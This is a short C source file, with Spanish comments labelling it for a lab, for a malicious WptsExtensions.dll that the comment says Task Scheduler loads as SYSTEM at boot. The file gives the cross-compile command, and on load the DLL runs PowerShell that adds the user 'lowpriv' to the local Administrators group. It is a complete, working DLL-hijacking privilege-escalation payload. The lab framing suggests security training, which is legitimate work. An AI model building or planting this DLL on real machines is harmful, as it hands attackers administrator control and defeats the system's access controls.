// WptsExtensions.dll para el lab: la carga el Programador de tareas (SYSTEM) al arrancar.
// Compilar en Kali:  x86_64-w64-mingw32-gcc wpts.c -shared -o WptsExtensions.dll
#include <windows.h>
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID x) {
    if (r == DLL_PROCESS_ATTACH)
        WinExec("powershell -nop -c \"Add-LocalGroupMember -SID S-1-5-32-544 -Member lowpriv\"", 0);
    return TRUE;
}
